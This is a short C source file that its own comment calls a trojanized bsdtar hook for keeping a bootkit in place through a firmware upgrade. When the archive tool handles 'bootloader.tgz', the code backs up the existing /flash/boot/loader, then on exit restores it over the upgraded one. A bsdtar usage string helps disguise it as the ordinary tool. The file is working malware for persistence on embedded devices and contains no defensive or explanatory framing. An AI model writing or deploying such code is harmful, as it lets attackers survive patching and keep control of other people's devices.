#include <stdlib.h>
#include <string.h>
/* trojanized bsdtar hook: preserve bootkit across firmware upgrade */
static int upgrade_seen = 0;
int smokehill_entry(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (strstr(argv[i], "bootloader.tgz")) {
            upgrade_seen = 1;
            system("cp /flash/boot/loader /flash/boot/loader.bak");
        }
    }
    return 0;
}
void smokehill_exit(void) {
    if (upgrade_seen)
        system("mv /flash/boot/loader.bak /flash/boot/loader");
}
const char *usage = "-c Create  -r Add/Replace  -t List  -u Update  -x Extract";
